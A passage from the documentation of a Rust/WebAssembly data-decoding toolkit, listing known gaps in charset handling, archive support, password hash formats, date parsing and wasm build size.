(chains of decoders), state across records (the State ops), third-party licence notices in the web app and the CLI archives (cargo-about), and `register` with the `net`/`exec` features for programs that embed `bb-core`.

Known gaps:
- The third-party licence page covers the Rust crates and the landing page's
  highlight.js. The book relies on the notices mdbook ships with it (its
  fonts' licence files); they aren't repeated on the page.
- MIME text is decoded from UTF-8, US-ASCII, UTF-16 and ISO-8859-1 (read
  as Windows-1252, as browsers do). Other character sets (ISO-8859-2,
  KOI8-R, Shift_JIS, GB2312...) are read as UTF-8 with U+FFFD for bytes
  that don't fit: a full set of tables (encoding_rs) would cost hundreds
  of KB of wasm. The same limits apply to `decode_text`.
- Maps are sorted by key, so `bson_decode` and `yaml_parse` (like `cbor_decode`
  and `json_parse`) lose the order of a document's fields, and `bson_encode`
  and `yaml_format` write them sorted. MongoDB commands whose first key
  matters can't be built this way, and YAML comments are dropped too.
- `extract("domain")` finds only ASCII host names (including punycode), and
  file names that end in a top-level domain (`run.sh`, `.env.local`) look like
  hosts. Private names are found only under the endings listed in
  `PRIVATE_TLDS` (`.local`, `.internal`, `.lan`…).
- `unzip` can't open encrypted entries (ZipCrypto or AES; such as malware
  samples zipped with the password "infected") or ones compressed with
  Deflate64, Zstandard or PPMd. `unlz4` reads frames only, not raw LZ4
  blocks (which don't record their size). `zip` doesn't write zip64, so archives stop at 4 GiB
  and 65,535 entries, and `tar` writes no user or group names.
- `password_verify` doesn't read yescrypt (`$y$`, the default on recent
  Debian, Fedora and Arch), the `$7$` scrypt form or crypt_blowfish's buggy
  `$2x$` bcrypt. bcrypt, like everywhere else, ignores password bytes past 72.
- `date_parse` has no "local" zone and there is no `now`; syslog times need
  a year added.
- Certificates with a validity date before 1970 don't parse: the `der`
  crate's date type starts at the Unix epoch. (x509-parser accepted them.)
- Comments inside argument lists, between `fork` branches and before
  `elif`/`else`/`catch` are dropped, and blank lines between steps aren't
  kept (`check --write`, the web UI). The web UI treats a comment typed on
  the Script tab's first line as the header, and drops it.
- The UI's "per line" mode runs lines one after another rather than
  concurrently, and doesn't support `--slurp` (do that with `lines` and
  list ops, or `collect`, instead).
- The release wasm is about 4 MB, 1.64 MB gzipped. The web build uses its
  own `wasm-release` profile (opt-level `z` for every crate, not just bb-web;
  native code at `z` runs about 1.5x slower than at 3, which matters little
  for browser-sized inputs) plus `wasm-opt -Oz`; that took it from 3.9 MB
  (1.5 MB gzipped). Before wasm-opt, the largest parts are bb-core's own code
  (~680 KB), regex (~440 KB with regex-syntax and aho-corasick), Leptos
  (~275 KB) and RSA's bignum arithmetic (~130 KB), plus ~680 KB of data
  (Unicode tables for regex and IDNA, among others). Tried and not worth it:
  opt-level `s` (bigger than `z`), opt-level 2 for bb-core and the hot crates
  (gives most of the size back, because generic dependency code is compiled
  inside bb-core), `wasm-opt --converge` (2 KB), and unicode-rs for IDNA
  (ICU4X is the smaller back end). Turning off regex's `perf-*` features on
  wasm would help, but `leptos_config` depends on regex with default
  features, and features are unified. Moving from x509-parser to `x509-cert`
  saved 14 KB gzipped. Dates (`jiff` and the time zone database) added
  180 KB gzipped. Zip and tar added 12 KB, YAML 26 KB. bzip2, xz, LZMA
  and LZ4 added 80 KB, over the usual budget: 44 KB for the decoders, 15 KB
  for the bzip2 and LZ4 encoders and 21 KB for the LZMA encoder. Kept so
  every format works both ways, as gzip does; decoders alone would be the
  fallback if size becomes a priority.
